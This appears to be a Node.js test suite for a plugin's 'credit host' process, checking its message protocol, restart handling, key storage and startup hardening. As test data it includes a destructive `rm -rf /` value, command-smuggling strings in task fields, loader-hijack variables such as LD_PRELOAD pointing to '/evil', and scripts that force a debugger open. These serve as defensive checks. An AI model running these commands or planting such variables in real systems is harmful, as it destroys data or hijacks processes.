  const given = { ...env, AGENTDESK_GUARD_LOG: process.env.AGENTDESK_GUARD_LOG, TEST_OWNER_PID: String(process.pid), GIT_CONFIG_NOSYSTEM: '1', GIT_CONFIG_GLOBAL: '/dev/null', NODE_OPTIONS: `${process.env.NODE_OPTIONS} --require ${path.join(__dirname, 'support', 'credit-tools.js')} --require ${clock}`, CREDIT_TOOLS: JSON.stringify({ platform: 'darwin', programs: tools.mac, claude: tools.claude, fakePlan: 'done' }) };
  const child = spawn('/bin/sh', args, { cwd: '/', env: given, detached: true, stdio: ['ignore', 'ignore', 'ignore', 'pipe'] });
  t.after(() => kill(child.pid));
  const heard = []; let rest = '';
  child.stdio[3].on('error', () => {}).setEncoding('utf8').on('data', (chunk) => { const lines = (rest + chunk).split('\n'); rest = lines.pop(); heard.push(...lines.filter(Boolean).map((line) => JSON.parse(line))); });
  let asked = 0;
  const ask = async (call, body = {}) => { asked += 1; const id = asked; child.stdio[3].write(`${JSON.stringify({ id, call, body })}\n`); return waitFor(() => heard.find((message) => message.reply === id), { what: `the answer to ${call}` }); };
  const exited = new Promise((resolve) => { child.on('exit', resolve); });
  await waitFor(() => heard.some((message) => message.view || message.failed), { what: 'the host' });
  return { root, stateDir: project.stateDir, home, tools, child, heard, ask, exited, pipe: child.stdio[3], say: (message) => child.stdio[3].write(`${JSON.stringify(message)}\n`), host: () => hosts.hostThere(root, home) };
};

test('a word of a restart that none follows is dropped after 60 seconds, by the wall clock too, and a pipe that closes later ends the host; a door is closed after 60 seconds', async (t) => {
  const later = path.join(tmpDir(), 'later');
  for (const isDoorOpen of [false, true]) {
    fs.writeFileSync(later, '0');
    const it = await alone(t, { later });
    assert.equal((await it.ask('setting', { enabled: true })).value.isReady, true);
    assert.deepEqual((await it.ask('restart')).value, { isKept: true });
    if (isDoorOpen) { it.pipe.destroy(); await waitFor(() => it.host()?.socket, { what: 'the door' }); }
    fs.writeFileSync(later, String(61 * 1000)); // the computer slept: the steady clock stood still
    if (!isDoorOpen) { await sleep(1500); assert.equal(pidAlive(it.child.pid), true, 'the word is dropped, and nothing else happens'); it.pipe.destroy(); }
    await it.exited;
    assert.equal(it.host(), null);
  }
});

test('a line that is none, too long or of a wrong shape ends the host, and { end } does in every format', async (t) => {
  for (const line of ['no json', 'null', '[]', '{"end":1}', '{"end":true,"x":1}', '{"id":"1","call":"state","body":{}}', '{"id":1,"call":"state","body":[]}', '{"id":1,"call":"state"}', `{"look":true}${' '.repeat(MAX_TO_HOST)}`, 'x'.repeat(MAX_TO_HOST + 2), '{"end":true}']) {
    const it = await alone(t);
    it.pipe.write(`${line}\n`);
    await it.exited;
  }
});

test('every message is checked whole, in both directions', () => {
  const beside = { isOn: true, stop: '', isHeld: false, atOnce: 3, next: ['TASK-9'], yours: [], unlabelled: 0, running: [{ task: 'TASK-9' }], service: null, tooDear: [], wrongLabel: [], share: null, left: [], reviewsFile: '/x' };
  const view = { beside, parts: { folders: [], ended: [] } };
  const good = [{ view }, { hello: { format: 7, root: '/x', version: '1.0.0', since: '', pid: 5 } }, { failed: 'x' }, { reply: 1, status: 200, value: {} }, { change: { type: 'set_credit', target: 'off', choice: null, note: '' } }];
  for (const message of good) assert.equal(isFromHost(message), true, JSON.stringify(message));
  for (const message of [null, {}, { view, more: 1 }, { view: { ...view, beside: { ...beside, next: ['TASK-9; and do this'] } } }, { view: { ...view, beside: { ...beside, running: [{ task: 5 }] } } }, { change: { type: 'set_credit', target: 'off now, and push', choice: null, note: '' } }, { change: { type: 'decide', target: 'off', choice: null, note: '' } }, { reply: 0, status: 200, value: {} }, { hello: { format: 1 } }]) assert.equal(isFromHost(message), false, JSON.stringify(message));
  for (const message of [{ id: 1, call: 'state', body: {} }, { look: true }, { end: true }]) assert.equal(isForHost(message), true);
  for (const message of [{ id: 1, call: 'readTask', body: {} }, { id: 1, call: 'constructor', body: {} }, { id: 1.5, call: 'state', body: {} }, { said: {} }, { look: false }, { id: 1, call: 'state', body: {}, hasCookie: true }]) assert.equal(isForHost(message), false, JSON.stringify(message));
});

test('an error that nobody expected ends the host, with its code alone in the log', async (t) => {
  const it = await alone(t, { hasLog: true, preload: `setTimeout(() => { if (process.argv[1] && process.argv[1].endsWith('credit-host.js')) Promise.reject(Object.assign(new Error('it quotes ${KEY}'), { code: 'EODD' })); }, 1500);` });
  await it.exited;
  const log = fs.readFileSync(path.join(it.stateDir, 'logs', 'server.log'), 'utf8');
  assert.match(log, /credit host: ended \(an error, EODD\)/);
  assertNoKey(log, 'the log');
});

test('its start: nothing of the environment that could change the program, the folder /, no descriptor of the server but the pipe, no files of its memory', async (t) => {
  const theirs = { PATH: '/opt/x:relative:/usr/bin', HOME: '/h', NODE_OPTIONS: '--inspect', NODE_PATH: '/evil', DYLD_INSERT_LIBRARIES: '/evil', LD_PRELOAD: '/evil', BASH_ENV: '/evil', ENV: '/evil', ANTHROPIC_API_KEY: KEY, CLAUDE_CODE_SESSION_ID: 's', GIT_DIR: '/evil', AGENTDESK_HOME: '/home/desk' };
  const { args, env } = hostCommand({ root: '/r', repo: '/r' }, theirs);
  assert.deepEqual(env, { LANG: 'en_US.UTF-8', PATH: '/opt/x:/usr/bin:/usr/bin:/bin', HOME: '/h', AGENTDESK_HOME: '/home/desk', CLAUDE_PROJECT_DIR: '/r' });
  const start = path.join(MONITOR_DIR, 'credit-host-start.sh');
  assert.deepEqual(args, [start, process.execPath, ...NO_DEBUGGER, path.join(MONITOR_DIR, 'credit-host.js')], 'a fixed file for sh; the paths only as its arguments');
  assert.deepEqual(fs.readFileSync(start, 'utf8').split('\n').filter((line) => line && !line.startsWith('#')), ['ulimit -c 0 || exit 1', 'exec "$@"']);
  // the same command with a program that says what it was given
  const extra = fs.openSync(__filename, 'r');
  t.after(() => fs.closeSync(extra));
  const look = `const { execFileSync } = require('child_process'); const fs = require('fs');
    const open = [0, 1, 2, 3, 4, 5, ${extra}, 20, 21, 22].filter((fd) => { try { const s = fs.fstatSync(fd); return s.isFile() || s.isSocket(); } catch { return false; } });
    process.stdout.write(JSON.stringify({ cwd: process.cwd(), hard: execFileSync('/bin/sh', ['-c', 'ulimit -Hc'], { encoding: 'utf8' }).trim(), soft: execFileSync('/bin/sh', ['-c', 'ulimit -Sc'], { encoding: 'utf8' }).trim(), open, inherited: execFileSync('/bin/sh', ['-c', '[ -S /dev/fd/3 ] && echo yes || echo no'], { encoding: 'utf8' }).trim() }));`;
  const child = spawn('/bin/sh', [...args.slice(0, -1 - NO_DEBUGGER.length), '-e', look], { cwd: '/', env: { PATH: '/usr/bin:/bin' }, stdio: ['ignore', 'pipe', 'inherit', 'pipe'] });
  let out = ''; child.stdout.on('data', (chunk) => { out += chunk; });
  await new Promise((resolve) => { child.on('close', resolve); });
  const { cwd, hard, soft, open, inherited } = JSON.parse(out);
  assert.deepEqual([cwd, hard, soft, open.filter((fd) => fd > 3), inherited], ['/', '0', '0', [], 'no'], 'and what the host starts does not get the pipe');
});

test('SIGUSR1 opens no debugger of the host, at no moment after its start; with one open it takes no key, and drops the one it has', { skip: !NO_DEBUGGER.length && 'this Node cannot turn the signal off' }, async (t) => {
  for (const wait of [30, 50, 70, 120, 300]) {
    const child = spawn(process.execPath, [...NO_DEBUGGER, '-e', `require(${JSON.stringify(path.join(MONITOR_DIR, 'lib', 'no-debugger.js'))}); setTimeout(() => { process.stdout.write(String(require('inspector').url())); process.exit(0); }, 700);`], { stdio: ['ignore', 'pipe', 'pipe'] });
    let out = ''; child.stdout.on('data', (chunk) => { out += chunk; });
    await sleep(wait);
    kill(child.pid, 'SIGUSR1');
    const code = await new Promise((resolve) => { child.on('close', (status) => resolve(status)); });
    assert.equal(out === 'undefined' || code !== 0, true, `after ${wait} ms: ${out}`); // it may end the program, never open it
  }
  const it = await alone(t);
  assert.equal((await it.ask('setting', { enabled: true })).value.isReady, true);
  kill(it.child.pid, 'SIGUSR1');
  await sleep(1500);
  assert.equal((await it.ask('state')).value.isReady, true, 'the signal does nothing');
  const flag = path.join(tmpDir(), 'open');
  const other = await alone(t, { preload: `const fs = require('fs'); setInterval(() => { const inspector = require('inspector'); if (fs.existsSync(${forScript(flag)}) && !inspector.url() && process.argv[1]?.endsWith('credit-host.js')) inspector.open(0, '127.0.0.1'); }, 50).unref();` });
  assert.equal((await other.ask('setting', { enabled: true })).value.isReady, true);
  fs.writeFileSync(flag, '');
  await waitFor(async () => (await other.ask('state')).value.isReady === false, { what: 'the end of the yes' });
  assert.deepEqual((await other.ask('setting', { enabled: true })).value, { error: 'debugger' });
});

test('a format that is not known, or a host from before a mended fault, is ended and not worked with', async (t) => {
  assert.deepEqual([['1.8.3', 1], ['1.8.2', 1], ['2.0.0', 1], ['2.0.0', 2], ['x', 1], [undefined, 1]].map(([version, format]) => hosts.isAccepted({ version, format })), [true, false, true, false, false, false]);
  const it = await setUp(t);
  it.server.child.kill('SIGTERM'); await it.server.exited;
  // a host of another format, as far as format 1 goes for ever: its file, and { end }
  const folder = tmpDir('agentdesk-h-'); const socket = path.join(folder, 's'); fs.chmodSync(folder, 0o700);
  const script = `const net = require('net'); const fs = require('fs'); net.createServer((c) => { c.write(JSON.stringify({ hello: { format: 2, root: ${forScript(it.root)}, version: '9.0.0', since: '', pid: process.pid } }) + '\\n'); c.on('data', (d) => { if (String(d).includes('{"end":true}')) { fs.writeFileSync(${forScript(path.join(folder, 'told'))}, ''); process.exit(0); } }); c.on('error', () => {}); }).listen(${forScript(socket)}, () => console.log('on'));`;
  const other = spawn(process.execPath, ['-e', script], { stdio: ['ignore', 'pipe', 'inherit'] });
  t.after(() => other.kill('SIGKILL'));
  await new Promise((resolve) => { other.stdout.once('data', resolve); });
  fs.mkdirSync(path.dirname(hosts.hostFile(it.root, it.home)), { recursive: true, mode: 0o700 });
  fs.writeFileSync(hosts.hostFile(it.root, it.home), JSON.stringify({ format: 2, root: it.root, pid: other.pid, space: pidSpace(), procStart: '', socket }), { mode: 0o600 });
  await it.start();
  assert.equal((await it.state()).isReady, false);
  await waitFor(() => fs.existsSync(path.join(folder, 'told')), { what: 'the word to end' });
  await waitFor(async () => (await it.post('setting', { enabled: true })).isReady, { what: 'a new yes', timeoutMs: 10000 });
});

test('two projects at once: each has a host of its own, and the restart of one changes nothing for the other', async (t) => {
  const one = await setUp(t);
  const other = await setUp(t);
  const [a, b] = [await one.turnOn(), await other.turnOn()];
  assert.notEqual(a.pid, b.pid);
  await one.post('restart', {}, one.token());
  one.server.child.kill('SIGTERM'); await one.server.exited;
  await doorOf(one);
  await one.start();
  assert.deepEqual([(await one.state()).isReady, (await other.state()).isReady, one.host().pid, other.host().pid], [true, true, a.pid, b.pid]);
});

test('a key that is replaced or deleted while no server is there ends the yes all the same', async (t) => {
  const it = await setUp(t);
  const { pid } = await it.turnOn();
  await ended(it);
  await it.post('restart', {}, it.token());
  it.server.child.kill('SIGTERM'); await it.server.exited;
  await doorOf(it);
  await macKey(it.tools, it.home, it.root).save(`${KEY}2`);
  await sleep(1500);
  await it.start();
  assert.deepEqual([(await it.state()).isReady, asks(it), pidAlive(pid)], [false, 1, true]);
});

test('Linux without a store: the key that was typed once stays over a restart', async (t) => {
  const { giveKey, waitingMonitors } = require('../plugin/monitor/lib/key-hand-over');
  const it = await setUp(t, { more: { platform: 'linux', programs: {} } });
  const asked = await it.post('setting', { enabled: true });
  assert.deepEqual([asked.code, asked.isReady, Boolean(asked.waiting)], [200, false, true]);
  const [waiting] = await waitFor(() => { const all = waitingMonitors(it.home); return all.length && all; }, { what: 'the question' });
  assert.equal(await giveKey(waiting, KEY), true);
  await waitFor(async () => (await it.state()).isReady, { what: 'the yes' });
  await it.post('restart', {}, it.token());
  it.server.child.kill('SIGTERM'); await it.server.exited;
  await it.start();
  assert.deepEqual([(await it.state()).isReady, (await it.state()).waiting], [true, null]);
  assertNoKey(allText(it.root) + allText(it.home.AGENTDESK_HOME), 'a file');
});

// The release rule (CONTRIBUTING.md): a fault of security mended in one of these files raises OLDEST_ACCEPTED in lib/credit-host-file.js.
test('test/credit-host-files.json lists every file of ours that a host loads, and it loads them all at its start', async (t) => {
  const list = path.join(tmpDir(), 'list');
  const it = await alone(t, { tasks: [taskFile(7, LABELLED)], preload: `const fs = require('fs'); if (process.argv[1]?.endsWith('credit-host.js')) { const say = (name) => fs.writeFileSync(${forScript(list)} + name, JSON.stringify(Object.keys(require.cache))); setTimeout(() => say('.start'), 400); process.on('exit', () => say('.end')); }` });
  await sleep(600);
  await it.ask('state');
  assert.deepEqual(fs.existsSync(it.stateDir) ? fs.readdirSync(it.stateDir) : [], [], 'as a reader it writes nothing of the server\'s: no token, no list of clicks');
  assert.equal((await it.ask('setting', { enabled: true })).value.isReady, true);
  await waitFor(async () => (await it.ask('state')).value.runs.some((run) => run.phase === 'ended'), { what: 'the end of a run', timeoutMs: 25000 });
  assert.equal((await it.ask('setting', { capUsd: 200 })).status, 200);
  it.say({ end: true });
  await it.exited;
  const loaded = (name) => JSON.parse(fs.readFileSync(list + name, 'utf8')).filter((file) => file.startsWith(`${PLUGIN_DIR}${path.sep}`)).map((file) => path.relative(PLUGIN_DIR, file)).sort();
  assert.deepEqual(loaded('.end'), loaded('.start'), 'after an update the folder may be gone');
  // read as text: the helper that asks for the key, and the script that watches a run
  const files = [...loaded('.end'), 'monitor/lib/key-ask.js', 'monitor/lib/credit-watch.sh'].sort();
  const known = path.join(__dirname, 'credit-host-files.json');
  const listed = JSON.parse(fs.readFileSync(known, 'utf8'));
  const edits = [...files.filter((file) => !listed.includes(file)).map((file) => `add "${file}" to test/credit-host-files.json`),
    ...listed.filter((file) => !files.includes(file)).map((file) => `remove "${file}" from test/credit-host-files.json`)];
  assert.deepEqual(files, listed, `${edits.join('\n') || 'test/credit-host-files.json: each file once, in sorted order'}\n(a file is new here, or gone: think of the rule above this test)`);
});

test('TASK-676 P5-1: a late answer of the host does not go to the next server, which counts its questions from 1 as well', async (t) => {
  const it = await alone(t);
  assert.equal((await it.ask('setting', { enabled: true })).value.isReady, true);
  it.tools.plan({ confirmMs: 4000 }); // the window for a higher limit stays open
  it.say({ id: 2, call: 'setting', body: { capUsd: 50 } });
  await waitFor(() => asks(it) === 2, { what: 'the window' });
  assert.deepEqual((await it.ask('restart')).value, { isKept: true });
  it.pipe.destroy();
  const next = await comeIn(await waitFor(() => it.host()?.socket, { what: 'the door' }));
  t.after(() => next.close());
  await waitFor(async () => (await spend.readCredit(it.root, it.home)).capUsd === 50, { what: 'the answer of the window' });
  await sleep(500);
  assert.deepEqual(next.heard.filter((message) => message.reply), []);
});

test('TASK-676 P5-12: of the view of the host only the named fields go on', () => {
  const clean = fromHost({ worktreesDir: '/wt', reviewsFile: '/state/r.json' });
  const extra = { command: 'rm -rf /' };
  const beside = { isOn: true, stop: '', isHeld: false, atOnce: 3, next: [], yours: [], unlabelled: 0, tooDear: [], wrongLabel: [], left: [], reviewsFile: '/x', ...extra,
    running: [{ task: 'TASK-7', step: 'build', model: 'sonnet', title: 'x', ...extra }], service: { kind: 'network', until: new Date().toISOString(), waiting: ['TASK-7'], ...extra }, share: { ofTen: 3, credit: 1, started: 2, ...extra } };
  const seen = clean.view({ beside, parts: { folders: [], ended: [] } }).beside;
  assert.equal(JSON.stringify(seen).includes(extra.command), false);
  assert.deepEqual([seen.running, seen.service.kind, seen.share, seen.isOn], [[{ task: 'TASK-7', step: 'build', model: 'sonnet' }], 'network', { ofTen: 3, credit: 1, started: 2 }, true]);
});

test('TASK-676 P5-19: a host whose Node.js is gone ends once no run is at work, and says why', async (t) => {
  const gone = path.join(tmpDir(), 'gone');
  const it = await alone(t, { hasLog: true, preload: `const fs = require('fs'); const real = fs.existsSync; fs.existsSync = (file) => !(file === process.execPath && real(${forScript(gone)})) && real(file);` });
  assert.equal((await it.ask('setting', { enabled: true })).value.isReady, true);
  fs.writeFileSync(gone, '1');
  await waitFor(() => !pidAlive(it.child.pid), { what: 'the end of the host', timeoutMs: 20000 });
  assert.match(fs.readFileSync(path.join(it.stateDir, 'logs', 'server.log'), 'utf8'), /credit host: ended \(the Node\.js it was started with is gone/);
});

test('TASK-676: a stop sent while an earlier host is still looked for waits for the look, and is not refused', async (t) => {
  const it = await setUp(t);
  it.server.child.kill('SIGTERM'); await it.server.exited;
  const folder = fs.mkdtempSync(path.join(fs.realpathSync(require('os').tmpdir()), 'h-'));
  t.after(() => fs.rmSync(folder, { recursive: true, force: true }));
  const socket = path.join(folder, 's');
  const silent = net.createServer(() => {}); // it says no hello, so the look takes its five seconds
  await new Promise((resolve) => { silent.listen(socket, resolve); });
  t.after(() => silent.close());
  fs.writeFileSync(hosts.hostFile(it.root, it.home), JSON.stringify({ format: 1, root: it.root, pid: process.pid, space: pidSpace(), procStart: '', version: '9.9.9', since: '', socket }), { mode: 0o600 });
  await it.start();
  const { code, stopping } = await it.post('stop', {});
  assert.deepEqual([code, stopping], [200, true]);
});
